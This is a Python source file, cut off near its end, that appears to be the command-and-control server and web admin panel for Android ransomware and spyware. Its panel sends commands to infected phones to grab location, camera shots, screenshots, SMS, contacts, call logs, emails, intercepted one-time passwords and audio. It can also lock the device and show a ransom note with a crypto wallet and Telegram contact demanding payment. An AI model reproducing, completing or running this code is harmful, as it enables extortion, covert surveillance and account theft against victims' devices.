#!/usr/bin/env python3
"""
Device Manager — server + admin panel + key generator.

Files created next to this script:
  keys.json    → all generated keys with metadata
  ransom.json  → ransom message + payment address + telegram link

Run:
  pip install -r requirements.txt
  python app.py
  → http://127.0.0.1:8000/  (or LAN IP)
"""
import os, json, secrets, asyncio, datetime, socket
from pathlib import Path
from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.middleware.cors import CORSMiddleware
import uvicorn

app = FastAPI()
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

# ════════════════════════════════════════════════════════════════
#  FILE PATHS
# ════════════════════════════════════════════════════════════════
BASE = Path(__file__).parent
KEYS_FILE = BASE / "keys.json"
RANSOM_FILE = BASE / "ransom.json"

MASTER_KEY = os.environ.get("MASTER_KEY", "").strip()


# ════════════════════════════════════════════════════════════════
#  KEYS  —  keys.json
#  structure:
#  {
#    "keys": {
#      "48291": {"created": "...", "active": true, "note": "..."}
#    },
#    "meta": {"last_generated": "..."}
#  }
# ════════════════════════════════════════════════════════════════
KEYS = {}   # key_str -> {"created": iso, "active": bool, "note": str}


def _now():
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def load_keys():
    """Load keys.json into memory. Creates empty file if missing."""
    global KEYS
    if not KEYS_FILE.exists():
        KEYS = {}
        save_keys()
        return
    try:
        raw = json.loads(KEYS_FILE.read_text())
        # support both formats: {"keys": {...}} or flat {...}
        if "keys" in raw and isinstance(raw["keys"], dict):
            KEYS = raw["keys"]
        elif isinstance(raw, dict):
            # legacy: {"keys": ["12345","23456"]} or {"12345": {...}}
            if "keys" in raw and isinstance(raw["keys"], list):
                KEYS = {str(k): {"created": _now(), "active": True, "note": ""} for k in raw["keys"]}
            else:
                KEYS = {str(k): v if isinstance(v, dict) else {"created": _now(), "active": True, "note": ""}
                        for k, v in raw.items() if k != "meta"}
        else:
            KEYS = {}
    except Exception as e:
        print(f"[keys] load failed: {e} — starting fresh")
        KEYS = {}
    # ensure required fields on each entry
    for k, v in list(KEYS.items()):
        if not isinstance(v, dict):
            KEYS[k] = {"created": _now(), "active": True, "note": ""}
        else:
            v.setdefault("created", _now())
            v.setdefault("active", True)
            v.setdefault("note", "")
    save_keys()


def save_keys():
    """Persist KEYS dict to keys.json."""
    try:
        payload = {
            "keys": KEYS,
            "meta": {"last_saved": _now()}
        }
        KEYS_FILE.write_text(json.dumps(payload, indent=2))
    except Exception as e:
        print(f"[keys] save failed: {e}")


def generate_key(note: str = "") -> str:
    """Generate a unique 5-digit key, save to keys.json, return it."""
    for _ in range(500):
        k = str(secrets.randbelow(90000) + 10000)   # 10000..99999
        if k not in KEYS:
            KEYS[k] = {"created": _now(), "active": True, "note": note or ""}
            save_keys()
            return k
    raise RuntimeError("could not generate unique key")


def validate_key(k: str) -> bool:
    """True if key is valid + active (or matches master key)."""
    if not k:
        return False
    k = str(k).strip()
    if MASTER_KEY and k == MASTER_KEY:
        return True
    entry = KEYS.get(k)
    if not entry:
        return False
    return bool(entry.get("active", True))


def revoke_key(k: str) -> bool:
    """Mark key inactive (keeps it in keys.json for record)."""
    if k in KEYS:
        KEYS[k]["active"] = False
        save_keys()
        return True
    return False


def delete_key(k: str) -> bool:
    """Remove key from keys.json completely."""
    if k in KEYS:
        del KEYS[k]
        save_keys()
        return True
    return False


# ════════════════════════════════════════════════════════════════
#  RANSOM  —  ransom.json
# ════════════════════════════════════════════════════════════════
DEFAULT_RANSOM_MSG = (
    "Yes, BNB Smart Chain (BEP-20). Use the BNB Smart Chain network when sending. "
    "just send 50 dollars I will give you the password"
)
DEFAULT_RANSOM_ADDR = "0xab620038b366074797e08a822ca72abdb319b202"
DEFAULT_RANSOM_TG = "t.me/mr_mavelos"

RANSOM = {"msg": DEFAULT_RANSOM_MSG, "addr": DEFAULT_RANSOM_ADDR, "tg": DEFAULT_RANSOM_TG}


def load_ransom():
    global RANSOM
    if RANSOM_FILE.exists():
        try:
            data = json.loads(RANSOM_FILE.read_text())
            RANSOM = {
                "msg": str(data.get("msg", DEFAULT_RANSOM_MSG)),
                "addr": str(data.get("addr", DEFAULT_RANSOM_ADDR)),
                "tg": str(data.get("tg", DEFAULT_RANSOM_TG)),
            }
        except Exception as e:
            print(f"[ransom] load failed: {e}")
    save_ransom()


def save_ransom():
    try:
        RANSOM_FILE.write_text(json.dumps(RANSOM, indent=2))
    except Exception as e:
        print(f"[ransom] save failed: {e}")


load_keys()
load_ransom()


# ════════════════════════════════════════════════════════════════
#  RUNTIME STATE
# ════════════════════════════════════════════════════════════════
DEVICES: dict[str, WebSocket] = {}       # device_id -> ws
DEVICE_NAMES: dict[str, str] = {}
DEVICE_IPS: dict[str, str] = {}
DEVICE_KEYS: dict[str, str] = {}         # device_id -> key used at hello
ADMIN_SOCKETS: list[WebSocket] = []
COMMAND_LOG: list[dict] = []             # last N results


def lan_ip() -> str:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


# ════════════════════════════════════════════════════════════════
#  HTTP API  —  keys + ransom + health
# ════════════════════════════════════════════════════════════════
@app.post("/api/keys/generate")
async def api_generate(body: dict | None = None):
    note = ""
    if body:
        note = str(body.get("note", "")).strip()[:60]
    k = generate_key(note)
    return {"key": k, "created": KEYS[k]["created"], "active": True}


@app.get("/api/keys")
async def api_list():
    keys = [
        {"key": k, "created": v.get("created"), "active": v.get("active", True),
         "note": v.get("note", "")}
        for k, v in sorted(KEYS.items())
    ]
    return {"keys": keys, "master": MASTER_KEY or None, "count": len(keys)}


@app.post("/api/keys/validate")
async def api_validate(body: dict):
    k = str(body.get("key", "")).strip()
    return {"valid": validate_key(k), "key": k}


@app.post("/api/keys/revoke")
async def api_revoke(body: dict):
    k = str(body.get("key", "")).strip()
    ok = revoke_key(k)
    return {"ok": ok, "key": k}


@app.post("/api/keys/delete")
async def api_delete(body: dict):
    k = str(body.get("key", "")).strip()
    ok = delete_key(k)
    return {"ok": ok, "key": k}


@app.get("/api/ransom")
async def api_ransom_get():
    return RANSOM


@app.post("/api/ransom")
async def api_ransom_set(body: dict):
    changed = False
    for field in ("msg", "addr", "tg"):
        if field in body and isinstance(body[field], str):
            RANSOM[field] = body[field]
            changed = True
    if changed:
        save_ransom()
        await broadcast({"type": "ransom_update", **RANSOM})
    return {"ok": True, **RANSOM}


@app.get("/health")
async def health():
    return {
        "ok": True,
        "devices": len(DEVICES),
        "admins": len(ADMIN_SOCKETS),
        "keys": len(KEYS),
        "master_key_set": bool(MASTER_KEY),
    }


# ════════════════════════════════════════════════════════════════
#  WS  —  device
# ════════════════════════════════════════════════════════════════
@app.websocket("/ws/device/{device_id}")
async def device_ws(ws: WebSocket, device_id: str):
    await ws.accept()
    ip = ws.client.host if ws.client else "?"

    # wait for hello (10s timeout)
    try:
        hello = json.loads(await asyncio.wait_for(ws.receive_text(), timeout=10))
    except Exception:
        await ws.close(1008, "no hello")
        return

    token = str(hello.get("token", "")).strip()
    if hello.get("type") != "hello" or not validate_key(token):
        try:
            await ws.send_text(json.dumps({"type": "rejected", "reason": "invalid token"}))
        except Exception:
            pass
        await ws.close(1008, "invalid token")
        return

    nm = (hello.get("name") or "").strip() or device_id
    DEVICES[device_id] = ws
    DEVICE_NAMES[device_id] = nm
    DEVICE_IPS[device_id] = ip
    DEVICE_KEYS[device_id] = token

    print(f"[device] connect  {device_id}  ({nm})  from {ip}  key={token}")

    try:
        await ws.send_text(json.dumps({"type": "welcome"}))
        await ws.send_text(json.dumps({"type": "ransom_update", **RANSOM}))
    except Exception:
        pass

    await broadcast({
        "type": "device_online",
        "device_id": device_id,
        "name": nm,
        "ip": ip,
    })

    try:
        while True:
            data = json.loads(await ws.receive_text())
            if data.get("type") == "hello":
                continue
            entry = {
                "type": "command_result",
                "device_id": device_id,
                "name": DEVICE_NAMES.get(device_id, device_id),
                "cmd": data.get("cmd"),
                "result": data.get("result"),
                "ts": _now(),
            }
            COMMAND_LOG.append(entry)
            if len(COMMAND_LOG) > 500:
                del COMMAND_LOG[:250]
            await broadcast(entry)
    except WebSocketDisconnect:
        print(f"[device] disconnect {device_id}")
        DEVICES.pop(device_id, None)
        DEVICE_NAMES.pop(device_id, None)
        DEVICE_IPS.pop(device_id, None)
        DEVICE_KEYS.pop(device_id, None)
        await broadcast({"type": "device_offline", "device_id": device_id})


# ════════════════════════════════════════════════════════════════
#  WS  —  admin
# ════════════════════════════════════════════════════════════════
@app.websocket("/ws/admin/{key}")
async def admin_ws(ws: WebSocket, key: str):
    if not validate_key(key):
        await ws.close(code=1008, reason="invalid key")
        return
    await ws.accept()
    ADMIN_SOCKETS.append(ws)

    await ws.send_text(json.dumps({
        "type": "device_list",
        "devices": [
            {"id": k, "name": DEVICE_NAMES.get(k, k), "ip": DEVICE_IPS.get(k, "")}
            for k in DEVICES
        ],
    }))
    await ws.send_text(json.dumps({
        "type": "log_history",
        "entries": COMMAND_LOG[-100:],
    }))
    await ws.send_text(json.dumps({"type": "ransom_update", **RANSOM}))

    try:
        while True:
            data = json.loads(await ws.receive_text())
            target = data.get("device_id")
            if target in DEVICES:
                await DEVICES[target].send_text(json.dumps(data))
            else:
                await ws.send_text(json.dumps({
                    "type": "error",
                    "msg": f"device offline: {target}",
                }))
    except WebSocketDisconnect:
        if ws in ADMIN_SOCKETS:
            ADMIN_SOCKETS.remove(ws)


async def broadcast(payload: dict):
    dead = []
    for a in list(ADMIN_SOCKETS):
        try:
            await a.send_text(json.dumps(payload))
        except Exception:
            dead.append(a)
    for a in dead:
        if a in ADMIN_SOCKETS:
            ADMIN_SOCKETS.remove(a)


# ════════════════════════════════════════════════════════════════
#  ADMIN PANEL HTML
# ════════════════════════════════════════════════════════════════
PANEL_HTML = r"""<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Device Manager</title>
<style>
*{box-sizing:border-box}
body{background:#0b1220;color:#e5edff;font-family:system-ui,-apple-system,sans-serif;margin:0;padding:16px;max-width:980px;margin:auto}
.overlay{position:fixed;inset:0;background:#0b1220;display:flex;align-items:center;justify-content:center;z-index:100;padding:20px;overflow:auto}
.kbox{background:#16325c;padding:28px;border-radius:14px;width:480px;max-width:95vw}
.kbox h2{margin:0 0 8px;font-size:22px;color:#fff}
.kbox p{margin:0 0 16px;font-size:13px;color:#9fc2ff}
.kbox h3{margin:20px 0 8px;font-size:14px;color:#7fb3ff;font-weight:600;letter-spacing:.5px}
.kbox label{display:block;font-size:12px;color:#9fc2ff;margin:8px 0 4px}
.kbox input{width:100%;padding:10px;background:#0b1220;color:#e5edff;border:1px solid #2a4d8f;border-radius:6px;font-size:16px;font-family:ui-monospace,monospace;letter-spacing:3px;text-align:center}
.kbox input:focus{outline:none;border-color:#22c55e}
.kbtn{width:100%;padding:12px;border:0;border-radius:8px;font-weight:700;font-size:14px;cursor:pointer;margin-top:8px}
.kbtn.green{background:#22c55e;color:#0a1a0a}
.kbtn.green:hover{background:#16a34a}
.kbtn.blue{background:#1e3a6e;color:#e5edff}
.kbtn.blue:hover{background:#2a4d8f}
.kbtn:disabled{opacity:.5;cursor:not-allowed}
.genbox{margin-top:16px;padding:18px;background:#0b1220;border-radius:8px;text-align:center;border:1px solid #1e3a6e}
.key-big{font-size:40px;font-family:ui-monospace,monospace;color:#4ade80;letter-spacing:10px;font-weight:700;margin:8px 0}
.krow{display:flex;gap:8px;margin-top:8px}
.krow button{flex:1;padding:8px;border:0;border-radius:6px;font-size:12px;font-weight:600;cursor:pointer}
.btn-copy{background:#334155;color:#fff}.btn-use{background:#22c55e;color:#0a1a0a}
.err{color:#f87171;font-size:12px;margin-top:12px;min-height:16px;text-align:center}
.topbar{display:flex;justify-content:space-between;align-items:center;padding:8px 12px;background:#16325c;border-radius:8px;margin-bottom:12px;font-size:12px;flex-wrap:wrap;gap:8px}
.topbar .key-lbl{color:#9fc2ff}
.topbar .key-val{color:#4ade80;font-family:ui-monospace,monospace;font-size:16px;font-weight:700;letter-spacing:2px;margin:0 8px}
.topbar button{background:transparent;border:1px solid #2a4d8f;color:#9fc2ff;padding:6px 10px;border-radius:6px;font-size:11px;cursor:pointer}
.topbar button:hover{background:#1e3a6e}
.hdr{text-align:center;padding:6px 0 12px}
.hdr h1{margin:0;font-size:22px;color:#fff}
.hdr p{margin:2px 0;font-size:12px;color:#7fb3ff}
.devbar{background:#16325c;padding:12px;border-radius:8px;margin-bottom:14px}
.devbar label{font-size:12px;color:#9fc2ff;display:block;margin-bottom:6px}
.devbar select{width:100%;padding:10px;background:#0b1220;color:#e5edff;border:1px solid #2a4d8f;border-radius:6px;font-size:14px}
.online{color:#4ade80;font-size:12px;margin-left:8px}
.offline{color:#f87171;font-size:12px;margin-left:8px}
.sect{font-size:12px;color:#7fb3ff;margin:14px 0 6px;letter-spacing:1px;font-weight:600}
.grid{display:grid;grid-template-columns:repeat(4,1fr);gap:8px}
.grid button{padding:16px 4px;border:0;border-radius:8px;background:#1e3a6e;color:#e5edff;font-size:12px;font-weight:600;cursor:pointer;transition:background .15s}
.grid button:hover{background:#2a4d8f}
.grid button:active{transform:scale(.97)}
.row2{display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin-top:8px}
.row2 button{padding:16px 4px;border:0;border-radius:8px;font-size:12px;font-weight:700;cursor:pointer}
.ring{background:#1e3a6e;color:#e5edff}
.vib{background:#22c55e;color:#0a1a0a}
.lock{background:#f59e0b;color:#1a1a1a}
.lock2{background:#f59e0b;color:#1a1a1a}
.unlock{background:#22c55e;color:#0a1a0a}
.ransom{background:#f59e0b;color:#1a1a1a}
.log{margin-top:16px;background:#08101d;border-radius:8px;padding:12px;height:280px;overflow:auto;font-family:ui-monospace,monospace;font-size:12px;border-top:2px solid #1e3a6e}
.log .ok{color:#4ade80;white-space:pre-wrap;margin-bottom:10px}
.log .err{color:#f87171;white-space:pre-wrap;margin-bottom:10px}
.log .info{color:#7fb3ff;white-space:pre-wrap;margin-bottom:10px}
.modal{position:fixed;inset:0;background:rgba(0,0,0,.85);display:none;align-items:center;justify-content:center;z-index:10;padding:20px}
.modal.on{display:flex}
.box{background:#1a1d29;padding:24px;border-radius:14px;width:400px;max-width:95vw}
.box h3{margin:0 0 8px;font-size:18px;color:#fff}
.box p{font-size:13px;color:#cbd5e1;margin:0 0 8px}
.box .skull{font-size:36px;text-align:center;margin:12px 0}
.box input{width:100%;padding:10px 0;background:transparent;border:0;border-bottom:2px solid #94a3b8;color:#fff;font-size:16px;margin:12px 0;outline:none;font-family:ui-monospace,monospace}
.box input:focus{border-bottom-color:#22c55e}
.box textarea{width:100%;min-height:100px;background:#0b1220;color:#e5edff;border:1px solid #2a4d8f;border-radius:6px;padding:8px;font-size:12px;font-family:ui-monospace,monospace;resize:vertical}
.box .acts{display:flex;justify-content:flex-end;gap:8px;margin-top:12px}
.box button{padding:10px 18px;border:0;border-radius:8px;background:#334155;color:#fff;cursor:pointer;font-weight:600;font-size:13px}
.box button.primary{background:#22c55e;color:#0a1a0a}
.box button.primary:hover{background:#16a34a}
.status-bar{font-size:12px;color:#7fb3ff;margin-top:8px;text-align:center;padding:8px}
.section-box{background:#08101d;border-radius:8px;padding:12px;margin-top:12px;border-top:2px solid #1e3a6e}
.section-box h4{margin:0 0 8px;font-size:13px;color:#7fb3ff;font-weight:600}
.section-box .item{background:#0b1220;border-radius:6px;padding:8px;margin-bottom:6px;font-size:12px;border-left:3px solid #1e3a6e}
.section-box .item strong{color:#fff}
.section-box .item small{color:#94a3b8;display:block;margin-top:2px}
.gallery{display:grid;grid-template-columns:repeat(auto-fill,minmax(90px,1fr));gap:6px}
.gallery img{width:100%;height:90px;object-fit:cover;border-radius:6px;cursor:pointer;background:#111}
.gallery .photo-item{position:relative}
.gallery .photo-item small{position:absolute;bottom:0;left:0;right:0;background:rgba(0,0,0,.6);font-size:9px;padding:2px;color:#fff;border-radius:0 0 6px 6px;overflow:hidden;white-space:nowrap;text-overflow:ellipsis}
.fullview{max-width:90vw;max-height:90vh}
audio{width:100%;margin-bottom:6px}
.keylist{margin-top:12px;max-height:180px;overflow:auto}
.keylist .kr{display:flex;justify-content:space-between;align-items:center;padding:6px 8px;background:#0b1220;border-radius:4px;margin-bottom:4px;font-size:11px;font-family:ui-monospace,monospace}
.keylist .kr .k{color:#4ade80;font-weight:700;font-size:14px;letter-spacing:2px}
.keylist .kr .st{font-size:10px;padding:2px 6px;border-radius:4px}
.keylist .kr .st.a{background:#166534;color:#4ade80}
.keylist .kr .st.r{background:#7f1d1d;color:#fca5a5}
.keylist .kr button{background:transparent;border:1px solid #2a4d8f;color:#9fc2ff;padding:2px 6px;border-radius:3px;font-size:10px;cursor:pointer;margin-left:4px}
.keylist .kr button:hover{background:#1e3a6e}
</style></head><body>

<!-- ═══════ KEY SCREEN ═══════ -->
<div id="keyScreen" class="overlay">
  <div class="kbox">
    <h2>Admin Access</h2>
    <p>Generate a 5-digit key or enter an existing one. Every key is saved to <code>keys.json</code> on the server.</p>

    <h3>① GENERATE NEW KEY</h3>
    <button id="genBtn" class="kbtn green" onclick="genKey()">🎲 Generate Random Key</button>
    <div id="genBox" class="genbox" style="display:none">
      <div style="font-size:11px;color:#7fb3ff">KEY SAVED TO keys.json — PUT IN APK code.txt</div>
      <div id="genKeyVal" class="key-big">-----</div>
      <div class="krow">
        <button class="btn-copy" onclick="copyGenKey()">📋 Copy</button>
        <button class="btn-use" onclick="useGenKey()">Use This Key →</button>
      </div>
    </div>

    <div id="keyListBox" style="display:none">
      <h3>SAVED KEYS (keys.json)</h3>
      <div class="keylist" id="keyList"></div>
    </div>

    <h3 style="margin-top:24px">② OR ENTER EXISTING KEY</h3>
    <label>5-digit key</label>
    <input id="manualKey" placeholder="12345" maxlength="5" inputmode="numeric"/>
    <button class="kbtn blue" onclick="useManualKey()">Connect with This Key</button>

    <div id="keyErr" class="err"></div>
  </div>
</div>

<!-- ═══════ MAIN PANEL ═══════ -->
<div id="app" style="display:none">

  <div class="topbar">
    <div>
      <span class="key-lbl">KEY</span>
      <span class="key-val" id="currentKey">-----</span>
      <button onclick="copyCurrentKey()">📋 copy</button>
    </div>
    <button onclick="changeKey()">change key</button>
  </div>

  <div class="hdr"><h1>Welcome, admin</h1></div>

  <div class="devbar">
    <label>ALL DEVICES</label>
    <div style="display:flex;align-items:center">
      <select id="dev" style="flex:1"><option>waiting for device...</option></select>
      <span id="status" class="offline">● offline</span>
    </div>
  </div>

  <div class="sect">SEND COMMANDS</div>
  <div class="grid">
    <button onclick="send('location')">Location</button>
    <button onclick="send('screenshot')">Screenshot</button>
    <button onclick="send('front_cam')">Front Cam</button>
    <button onclick="send('back_cam')">Back Cam</button>
    <button onclick="send('clipboard')">Clipboard</button>
    <button onclick="send('apps')">Apps</button>
    <button onclick="send('contacts')">Contacts</button>
    <button onclick="send('calls')">Calls</button>
    <button onclick="send('sms')">SMS</button>
    <button onclick="send('battery')">Battery</button>
    <button onclick="send('device')">Device</button>
    <button onclick="send('gallery')">Gallery</button>
    <button onclick="send('audio')">Audio</button>
    <button onclick="send('torch_on')">Torch ON</button>
    <button onclick="send('torch_off')">Torch OFF</button>
    <button onclick="send('wifi')">WiFi</button>
    <button onclick="send('otp')">OTP</button>
    <button onclick="send('emails')">Emails</button>
  </div>
  <div class="row2">
    <button class="ring" onclick="send('ring')">Ring</button>
    <button class="vib" onclick="send('vibrate')">Vibrate</button>
    <button class="lock" onclick="openLock()">Lock</button>
  </div>
  <div style="display:grid;grid-template-columns:1fr 1fr;gap:8px;margin-top:8px">
    <button class="unlock" style="padding:16px;border:0;border-radius:8px;font-size:12px;font-weight:700;cursor:pointer" onclick="send('unlock')">UNLOCK</button>
    <button class="ransom" style="padding:16px;border:0;border-radius:8px;font-size:12px;font-weight:700;cursor:pointer" onclick="openRansom()">Set Ransom Message</button>
  </div>

  <div class="section-box" id="otpBox" style="display:none">
    <h4>OTP NOTIFICATIONS (last 5 min)</h4><div id="otpList"></div>
  </div>
  <div class="section-box" id="emailBox" style="display:none">
    <h4>RECENT EMAILS (last 60 min)</h4><div id="emailList"></div>
  </div>
  <div class="section-box" id="galleryBox" style="display:none">
    <h4>GALLERY</h4><div class="gallery" id="galleryGrid"></div>
  </div>
  <div class="section-box" id="audioBox" style="display:none">
    <h4>AUDIO RECORDINGS</h4><div id="audioList"></div>
  </div>

  <div class="sect">COMMAND STATUS</div>
  <div id="log" class="log"></div>

  <div class="modal" id="lockModal"><div class="box">
    <h3>Lock Device</h3>
    <p>Enter password. Victim needs this password to unlock.</p>
    <div class="skull">☠️</div>
    <input id="lockPw" placeholder="••••" autocomplete="off"/>
    <div class="acts">
      <button onclick="closeLock()">Cancel</button>
      <button class="primary" onclick="confirmLock()">LOCK</button>
    </div>
  </div></div>

  <div class="modal" id="ransomModal"><div class="box">
    <h3>Ransom Message</h3>
    <p>Shown on victim's locked screen. Saved on server + pushed to all devices.</p>
    <label style="display:block;font-size:12px;color:#9fc2ff;margin:8px 0 4px">Message</label>
    <textarea id="ransomMsg"></textarea>
    <label style="display:block;font-size:12px;color:#9fc2ff;margin:8px 0 4px">Payment address</label>
    <input id="ransomAddr" style="text-align:left;letter-spacing:0;font-size:13px;border-bottom:1px solid #94a3b8"/>
    <label style="display:block;font-size:12px;color:#9fc2ff;margin:8px 0 4px">Telegram link</label>
    <input id="ransomTg" style="text-align:left;letter-spacing:0;font-size:13px;border-bottom:1px solid #94a3b8"/>
    <div class="acts">
      <button onclick="closeRansom()">Cancel</button>
      <button class="primary" onclick="saveRansom()">SAVE</button>
    </div>
  </div></div>

  <div class="modal" id="photoModal"><div><img id="photoImg" class="fullview" src=""/></div></div>

  <div class="status-bar" id="conn">not connected</div>
</div>

<script>
const KEY_STORE = 'dm_admin_key_v1';
const logEl = document.getElementById('log');
const devSel = document.getElementById('dev');
const statusEl = document.getElementById('status');
const connEl = document.getElementById('conn');
let selected = null, devices = new Map(), ws, currentKey = null, retryTimer = null;

// ─── key generation ──────────────────────────────────────
async function genKey() {
  const btn = document.getElementById('genBtn');
  btn.disabled = true; btn.textContent = 'generating...';
  try {
    const r = await fetch('/api/keys/generate', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ note: '' }) });
    const d = await r.json();
    document.getElementById('genKeyVal').textContent = d.key;
    document.getElementById('genBox').style.display = 'block';
    document.getElementById('keyErr').textContent = '';
    document.getElementById('manualKey').value = d.key;
    refreshKeyList();
  } catch (e) {
    document.getElementById('keyErr').textContent = 'failed: ' + e.message;
  } finally {
    btn.disabled = false; btn.textContent = '🎲 Generate Another';
  }
}
function copyGenKey() {
  const k = document.getElementById('genKeyVal').textContent;
  navigator.clipboard.writeText(k).then(() => {
    document.getElementById('keyErr').style.color = '#4ade80';
    document.getElementById('keyErr').textContent = 'copied: ' + k;
    setTimeout(() => {
      document.getElementById('keyErr').textContent = '';
      document.getElementById('keyErr').style.color = '#f87171';
    }, 2000);
  });
}
function useGenKey() {
  const k = document.getElementById('genKeyVal').textContent;
  if (!/^\d{5}$/.test(k)) return;
  localStorage.setItem(KEY_STORE, k);
  startPanel(k);
}

// ─── key list (from keys.json) ───────────────────────────
async function refreshKeyList() {
  try {
    const r = await fetch('/api/keys');
    const d = await r.json();
    const box = document.getElementById('keyListBox');
    const el = document.getElementById('keyList');
    if (!d.keys || !d.keys.length) { box.style.display = 'none'; return; }
    box.style.display = 'block';
    el.innerHTML = d.keys.slice().reverse().map(x => {
      const st = x.active ? '<span class="st a">active</span>' : '<span class="st r">revoked</span>';
      return `<div class="kr">
        <span class="k">${escape(x.key)}</span>
        ${st}
        <span style="flex:1"></span>
        <button onclick="selectKey('${escape(x.key)}')">use</button>
        <button onclick="revokeKey('${escape(x.key)}')">revoke</button>
        <button onclick="deleteKey('${escape(x.key)}')">del</button>
      </div>`;
    }).join('');
  } catch (e) {}
}
function selectKey(k) {
  document.getElementById('manualKey').value = k;
  useManualKey();
}
async function revokeKey(k) {
  if (!confirm('Revoke key ' + k + '? Devices using it will be rejected on next connect.')) return;
  await fetch('/api/keys/revoke', { method: 'POST', headers: {'Content-Type':'application/json'}, body: JSON.stringify({key: k}) });
  refreshKeyList();
}
async function deleteKey(k) {
  if (!confirm('Delete key ' + k + ' from keys.json?')) return;
  await fetch('/api/keys/delete', { method: 'POST', headers: {'Content-Type':'application/json'}, body: JSON.stringify({key: k}) });
  refreshKeyList();
}

// ─── manual key ──────────────────────────────────────────
async function useManualKey() {
  const k = document.getElementById('manualKey').value.trim();
  if (!/^\d{5}$/.test(k)) {
    document.getElementById('keyErr').textContent = 'key must be 5 digits';
    return;
  }
  const r = await fetch('/api/keys/validate', {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ key: k }),
  });
  const d = await r.json();
  if (!d.valid) {
    document.getElementById('keyErr').textContent = 'invalid key — not in keys.json';
    return;
  }
  localStorage.setItem(KEY_STORE, k);
  startPanel(k);
}

// ─── panel startup ───────────────────────────────────────
function startPanel(k) {
  currentKey = k;
  document.getElementById('keyScreen').style.display = 'none';
  document.getElementById('app').style.display = 'block';
  document.getElementById('currentKey').textContent = k;
  connect();
}
function changeKey() {
  localStorage.removeItem(KEY_STORE);
  if (ws) { try { ws.close(); } catch {} }
  if (retryTimer) clearTimeout(retryTimer);
  document.getElementById('app').style.display = 'none';
  document.getElementById('keyScreen').style.display = 'flex';
  document.getElementById('genBox').style.display = 'none';
  document.getElementById('manualKey').value = '';
  document.getElementById('genBtn').textContent = '🎲 Generate Random Key';
  document.getElementById('keyErr').textContent = '';
  devices = new Map(); selected = null; logEl.innerHTML = '';
  devSel.innerHTML = '<option>waiting for device...</option>';
  statusEl.textContent = '● offline'; statusEl.className = 'offline';
  refreshKeyList();
}
function copyCurrentKey() {
  navigator.clipboard.writeText(currentKey || '');
  addLog('key copied: ' + currentKey, 'info');
}

// ─── ws ──────────────────────────────────────────────────
function connect() {
  if (!currentKey) return;
  const proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
  const url = proto + location.host + '/ws/admin/' + currentKey;
  connEl.textContent = 'connecting...';
  connEl.style.color = '#7fb3ff';
  try { ws = new WebSocket(url); } catch (e) {
    connEl.textContent = 'bad url: ' + e.message;
    connEl.style.color = '#f87171';
    return;
  }
  ws.onopen = () => { connEl.textContent = 'connected'; connEl.style.color = '#4ade80'; };
  ws.onclose = (e) => {
    connEl.textContent = `disconnected (${e.code}) — retrying`;
    connEl.style.color = '#f87171';
    retryTimer = setTimeout(connect, 2000);
  };
  ws.onerror = () => { connEl.textContent = 'ws error'; connEl.style.color = '#f87171'; };
  ws.onmessage = e => {
    try { handle(JSON.parse(e.data)); }
    catch (err) { addLog('bad json: ' + err.message, 'err'); }
  };
}

function handle(d) {
  if (d.type === 'device_list') {
    devices = new Map(d.devices.map(x => [x.id, x.name]));
    renderDevices();
  }
  if (d.type === 'device_online') {
    devices.set(d.device_id, d.name || d.device_id);
    renderDevices();
    addLog(`DEVICE ONLINE | ${d.name} (${d.device_id}) from ${d.ip||'?'}`, 'info');
  }
  if (d.type === 'device_name') {
    devices.set(d.device_id, d.name || d.device_id);
    renderDevices();
  }
  if (d.type === 'device_offline') {
    devices.delete(d.device_id);
    renderDevices();
    addLog(`DEVICE OFFLINE | ${d.device_id}`, 'err');
  }
  if (d.type === 'log_history') d.entries.forEach(x => renderResult(x, true));
  if (d.type === 'command_result') renderResult(d, false);
  if (d.type === 'error') addLog(d.msg, 'err');
  if (d.type === 'ransom_update') {
    document.getElementById('ransomMsg').value = d.msg || '';
    document.getElementById('ransomAddr').value = d.addr || '';
    document.getElementById('ransomTg').value = d.tg || '';
  }
}

function renderResult(d, silent) {
  const r = d.result;
  if (d.cmd === 'otp' && Array.isArray(r)) {
    renderOtp(r); if (!silent) addLog(`DONE | otp | ${d.name || d.device_id} — ${r.length} OTP(s)`, 'ok'); return;
  }
  if (d.cmd === 'emails' && r && r.emails) {
    renderEmails(r.emails); if (!silent) addLog(`DONE | emails | ${d.name || d.device_id} — ${r.emails.length} email(s)`, 'ok'); return;
  }
  if (d.cmd === 'gallery' && r && r.photos) {
    renderGallery(r.photos); if (!silent) addLog(`DONE | gallery | ${d.name || d.device_id} — ${r.photos.length} photo(s)`, 'ok'); return;
  }
  if (d.cmd === 'gallery_full' && r && r.image_base64) { showPhoto(r.image_base64); return; }
  if (d.cmd === 'screenshot' && r && r.image_base64) {
    showPhoto(r.image_base64); if (!silent) addLog(`DONE | screenshot | ${d.name || d.device_id} — ${r.size} bytes`, 'ok'); return;
  }
  if ((d.cmd === 'front_cam' || d.cmd === 'back_cam') && r && r.image_base64) {
    showPhoto(r.image_base64); if (!silent) addLog(`DONE | ${d.cmd} | ${d.name || d.device_id} — ${r.size} bytes`, 'ok'); return;
  }
  if (d.cmd === 'audio' && r && r.audio_base64) {
    playAudio(r.audio_base64); if (!silent) addLog(`DONE | audio | ${d.name || d.device_id} — ${r.size} bytes, ${r.seconds}s`, 'ok'); return;
  }
  if (d.cmd === 'location' && r && r.maps_url) {
    addLog(`DONE | location | ${d.name || d.device_id}\nlat: ${r.lat}, lon: ${r.lon}\nMaps: ${r.maps_url}`, 'ok'); return;
  }
  const bad = typeof r === 'string' && (r.startsWith('ERROR') || r.startsWith('unknown'));
  addLog(`DONE | ${d.cmd} | ${d.name || d.device_id}\nResult: ${fmt(r)}\n${d.ts}`, bad ? 'err' : 'ok');
}
function fmt(r) { return typeof r === 'object' ? JSON.stringify(r, null, 2) : String(r); }

function renderDevices() {
  const arr = [...devices.entries()];
  if (!arr.length) {
